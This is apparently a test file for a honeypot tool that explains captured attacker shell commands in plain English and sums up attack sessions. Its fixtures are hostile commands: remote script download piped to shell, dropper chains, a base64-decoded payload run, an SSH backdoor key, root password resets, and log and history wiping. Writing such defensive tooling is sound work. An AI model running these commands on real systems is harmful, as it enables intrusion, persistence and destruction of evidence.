import { describe, it, expect } from "vitest";
import { explainStep, explainScript, describeCommand, summariseSession } from "../lib/explain";
import { compactStep, splitSteps } from "../lib/steps";

/**
 * The commands below are ones the honeypot has captured, or the same shape
 * with the address replaced. A wrong explanation is worse than a missing one,
 * so what must stay null is tested as carefully as what must not.
 */

const texts = (command) => explainScript(command).map((s) => s.text);

describe("splitSteps", () => {
  it("splits on ; and newlines, but not inside quotes", () => {
    expect(splitSteps("uname -a; echo 'a;b' > k\n./a")).toEqual(["uname -a", "echo 'a;b' > k", "./a"]);
  });

  it("keeps a $(…) with several commands in it whole", () => {
    expect(splitSteps("x=$(cd /tmp; ls); id")).toEqual(["x=$(cd /tmp; ls)", "id"]);
  });

  it("does not let an unclosed $( swallow the rest", () => {
    expect(splitSteps("echo $(id; ls")).toEqual(["echo $(id", "ls"]);
  });

  it("does not read an apostrophe in a comment as a quote", () => {
    expect(splitSteps("# don't stop\nwget http://198.51.100.7/a; id")).toEqual([
      "# don't stop",
      "wget http://198.51.100.7/a",
      "id",
    ]);
  });

  it("returns something for text with no steps in it", () => {
    expect(splitSteps(";;")).toEqual([";;"]);
  });
});

describe("compactStep", () => {
  it("shortens a base64 run and counts what it dropped", () => {
    const { text, omitted } = compactStep(`echo ${"A".repeat(100)}`);
    expect(text).toBe(`echo ${"A".repeat(16)}…`);
    expect(omitted).toBe(84);
  });
});

describe("explainStep", () => {
  it.each([
    // Looking around: the most common commands on the honeypot.
    ["uname -s -v -n -r -m", "Asks for the operating system, machine name, kernel version and processor type"],
    ["/bin/./uname -s -v -n -r -m", "Asks for the operating system, machine name, kernel version and processor type"],
    ["uname -a", "Asks for the system's name, version and processor type"],
    ["uname -m 2 > /dev/null", "Asks what type of processor the machine has"],
    ["cat /proc/uptime 2 > /dev/null | cut -d. -f1", "Reads how long the machine has been running"],
    ["whoami", "Asks which account it is logged in as"],
    ["cat /proc/cpuinfo | grep name | wc -l", "Counts the processor cores"],
    ["cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'", "Asks which processor the machine has"],
    ["free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'", "Asks how much memory there is and how much is free"],
    ["ls -lh $(which ls)", "Looks at the ls program's file: its size and date"],
    ["which ls", "Asks where the ls program is"],
    ["crontab -l", "Lists the scheduled tasks"],
    ["ps | grep '[Mm]iner'", "Checks whether a program with “miner” in its name is running"],
    ["wc -l < /etc/passwd", "Counts the user accounts"],
    ["[ -f /etc/os-release ]", "Checks whether /etc/os-release exists"],
    ["uptime=$(cat /proc/uptime 2>/dev/null | cut -d. -f1)", "Reads how long the machine has been running"],
    ["nproc || grep -c ^processor /proc/cpuinfo", "Counts the processor cores"],
    ["/ip cloud print", "A command for MikroTik routers: asks for the router's cloud address"],
    ["ls --help 2>&1", "Asks for the help text of ls"],
    ["curl -s ipinfo.io", "Asks ipinfo.io for this machine's public address"],
    // Fetching and running.
    ["wget http://203.0.113.5/bins.sh", "Downloads bins.sh from 203.0.113.5"],
    ["wget 203.0.113.5/bins.sh", "Downloads bins.sh from 203.0.113.5"],
    ["wget -q -T 15 -t 1 -O /tmp/x http://203.0.113.5/bot_${arch}", "Downloads a file from 203.0.113.5 and saves it as x"],
    ["curl -O http://203.0.113.5:8081/a.sh", "Downloads a.sh from 203.0.113.5"],
    ["busybox wget http://x.example/y.sh", "Downloads y.sh from x.example"],
    ["tftp 203.0.113.5 -c get t.sh", "Downloads t.sh from 203.0.113.5 over TFTP"],
    ["curl -s http://203.0.113.5/x.sh | sh", "Downloads x.sh from 203.0.113.5, then runs it straight away"],
    ["wget -qO- http://203.0.113.5/x.sh | bash", "Downloads x.sh from 203.0.113.5, then runs it straight away"],
    ["curl http://203.0.113.5/x.sh || wget http://203.0.113.5/x.sh -O -", "Fetches x.sh from 203.0.113.5"],
    ["bash -c {echo,aWQ=}|{base64,-d}|{bash,-i}", "Decodes an encoded script and runs it"],
    ["chmod +x '/root/.16'", "Makes .16 executable, so it can be run"],
    ["chmod 777 bins.sh", "Makes bins.sh executable, so it can be run"],
    ["./bins.sh", "Runs bins.sh"],
    ["/dev/shm/.s &", "Runs .s in the background"],
    ["cd /tmp || cd /var/run || cd /mnt", "Moves to /tmp, or another folder if that fails"],
    // Staying and hiding.
    [
      'cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3Nz user">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~',
      "Deletes .ssh, then adds an SSH key that lets its holder log in without a password",
    ],
    ["chattr -ia .ssh", "Removes the lock that stops .ssh being changed"],
    ["chattr +ai ~/.ssh/authorized_keys", "Locks authorized_keys so it cannot be changed or deleted"],
    ["echo root:abc123 | chpasswd", "Sets a new password for the root account"],
    ['echo -e "admin\\nNewPass12\\nNewPass12"|passwd', "Sets a new password for the account it is logged in as"],
    ["echo '1234' | sudo -S chmod +x '/root/.16'", "Makes .16 executable as administrator, giving the password “1234”"],
    ["useradd -m -s /bin/bash admin1", "Creates the account admin1"],
    ["usermod -aG sudo admin1", "Gives the admin1 account administrator rights"],
    ["pkill -9 secure.sh", "Stops any running program called secure.sh"],
    ["echo > /etc/hosts.deny", "Empties hosts.deny, the list of blocked addresses"],
    ["cat /dev/null >/root/.bash_history", "Clears the command history"],
    ["history -c", "Clears the command history"],
    ["unset HISTFILE", "Turns off the command history for this session"],
    ["export HISTFILE=/dev/null", "Turns off the command history for this session"],
    ["iptables -F", "Clears the firewall rules"],
    ["rm -rf /var/log/wtmp", "Deletes system logs"],
    ["rm -rf *", "Deletes everything in the current folder"],
    // Markers.
    ["echo xsec", "Prints “xsec”"],
    ['echo -e "\\x6F\\x6B"', "Prints “ok”, written as character codes"],
    ["exit", "Logs out"],
  ])("%s", (command, expected) => {
    expect(explainStep(command)).toBe(expected);
  });

  it.each([
    ["an unknown program", "lockr -ia .ssh"],
    ["an unknown program after a known one", "uname -a && frobnicate"],
    ["a branch whose outcome the text does not show", "wget http://203.0.113.5/a || rm -rf /tmp/b"],
    ["shell syntax", "esac"],
    ["an open quote", "echo 'abc"],
    ["chmod with no file", "chmod 777"],
    ["a filter reading a pipe into an unknown program", "echo -n I | od -to2 | awk '{print $2}'"],
    ["inline code", "python3 -c 'import os'"],
    ["a word that only looks like a command", "root"],
    ["the SSH client's environment", "request_env: LANG=en_US.UTF-8"],
    ["a web page pasted into the shell", "<!DOCTYPE HTML PUBLIC>"],
    ["find with an action", "find /var/log -type f -exec truncate -s 0 {} +"],
    ["reading one known file among unknown ones", "grep -i key /etc/passwd /opt/secrets.env"],
    ["an address it cannot make out", "wget not-a-host"],
    ["nothing", ""],
    ["whitespace", "   "],
  ])("says nothing for %s", (_, command) => {
    expect(explainStep(command)).toBeNull();
  });

  it("does not guess at intent", () => {
    // Deleting is all the command shows. "To hide the evidence" would be ours.
    expect(explainStep("rm -rf /tmp/secure.sh")).toBe("Deletes secure.sh");
  });

  it("does not repeat a marker it had to decode, unless it is a plain one", () => {
    // Botnets sign their work in escapes; some signatures are slurs.
    expect(explainStep("echo -e '\\147\\141\\171'")).toBe("Prints a word written as character codes");
  });

  it.each([null, undefined, 42, {}])("survives %s", (value) => {
    expect(explainStep(value)).toBeNull();
  });

  it("does not choke on a megabyte of pasted binary", () => {
    const started = performance.now();
    expect(() => explainStep(`echo ${"\\x7f\\x45".repeat(125_000)}`)).not.toThrow();
    expect(performance.now() - started).toBeLessThan(1500);
  });

  it("is not confused by names that exist on every object", () => {
    expect(explainStep("constructor")).toBeNull();
    expect(explainStep("toString -a")).toBeNull();
    expect(explainStep("__proto__")).toBeNull();
  });
});

describe("explainScript", () => {
  it("tells a dropper as a story, carrying the file from step to step", () => {
    expect(texts("cd /tmp || cd /run; wget http://203.0.113.5/ssh; chmod 777 ssh; ./ssh; rm -rf ssh; rm -rf ssh.1")).toEqual([
      "Moves to /tmp, or another folder if that fails",
      "Downloads ssh from 203.0.113.5",
      "Makes the downloaded file ssh executable, so it can be run",
      "Runs the downloaded file ssh",
      "Deletes the downloaded file ssh after running it",
      "Deletes ssh.1",
    ]);
  });

  it("follows variables to the address they hold", () => {
    const script = 'SRV="http://203.0.113.5/bins/"\nURL="$SRV/$NAME"\nwget -qO "$DST" "$URL" || curl -sfLo "$DST" "$URL"\nchmod +x "$DST"\n"$DST" &';
    expect(texts(script)).toEqual([
      null,
      null,
      "Downloads a file from 203.0.113.5",
      "Makes the downloaded file executable, so it can be run",
      "Runs the downloaded file in the background",
    ]);
  });

  it("does not present a file's contents as commands", () => {
    const steps = texts("cat > x.sh << EOF\nrm -rf /\nwget http://203.0.113.5/a\nEOF\nid");
    expect(steps.slice(1, 4)).toEqual([null, null, null]);
    expect(steps[4]).toMatch(/^Asks which account/);
  });

  it("does not report clean-up inside a condition as something that happened", () => {
    const steps = texts('if [ ! -s "$D" ]; then\nrm -f "$D"\nexit 1\nfi\nid');
    expect(steps.slice(0, -1).every((t) => t === null)).toBe(true);
  });

  it("says a script that deletes itself does so", () => {
    expect(texts('rm -f "$0"')).toEqual(["Deletes its own script file"]);
  });

  it("only calls it logging out when it ends the session", () => {
    expect(texts("#!/bin/sh\nid\nexit 0")[2]).toBeNull();
    expect(texts("id; exit")[1]).toBe("Logs out");
  });
});

describe("describeCommand", () => {
  it("puts a one-line attack in one sentence", () => {
    expect(describeCommand("cd /tmp; wget http://203.0.113.5/a.sh; chmod +x a.sh; ./a.sh; rm -f a.sh")).toBe(
      "Downloads a.sh from 203.0.113.5, makes it executable, runs it, then deletes it"
    );
  });

  it("counts, rather than describing the first of many", () => {
    const one = (n) => `wget http://203.0.113.5/${n}; chmod +x ${n}; ./${n}; rm -f ${n}`;
    expect(describeCommand(["mips", "arm", "x86"].map(one).join("; "))).toBe(
      "Downloads 3 files from 203.0.113.5, makes them executable, runs them, then deletes them"
    );
  });

  it("says when parts of it are not explained", () => {
    expect(describeCommand("uname -a; frobnicate --now")).toBe(
      "Among other things, asks for the system's name, version and processor type"
    );
  });

  it("stays quiet when all it knows is a marker inside something bigger", () => {
    expect(describeCommand("echo START; frobnicate --now")).toBeNull();
  });
});

describe("summariseSession", () => {
  const at = (command) => ({ command });
  const login = { username: "root", password: "123456" };

  it("sums up a whole attack", () => {
    expect(
      summariseSession([
        {},
        login,
        at("uname -a"),
        at("wget http://203.0.113.5/a.sh; chmod +x a.sh; ./a.sh; rm -f a.sh"),
      ])
    ).toBe(
      "The attacker logged in as root, looked at what kind of machine it was on and downloaded a.sh from 203.0.113.5. " +
        "It then tried to run it and deleted it."
    );
  });

  it("carries a download from one command to the next", () => {
    expect(summariseSession([login, at("wget http://203.0.113.5/a"), at("./a")])).toBe(
      "The attacker logged in as root, downloaded a from 203.0.113.5 and tried to run it."
    );
  });

  it("names the login that worked, which is the last one before a command", () => {
    const text = summariseSession([{ username: "admin", password: "x" }, login, at("id"), { username: "late", password: "x" }]);
    expect(text).toBe("The attacker logged in as root and checked which account it had.");
  });

  it("does not claim a file was run when it was only fetched", () => {
    expect(summariseSession([login, at("wget http://203.0.113.5/a")])).not.toMatch(/run/);
  });

  it("does not claim the honeypot ran anything", () => {
    expect(summariseSession([at("./a")])).toBe("The attacker tried to run a program called a.");
  });

  it.each([
    ["no events", []],
    ["nothing", null],
    ["a login and nothing else", [login]],
    ["only markers", [login, at("echo hello")]],
  ])("is null for %s", (_, events) => {
    expect(summariseSession(events)).toBeNull();
  });
});
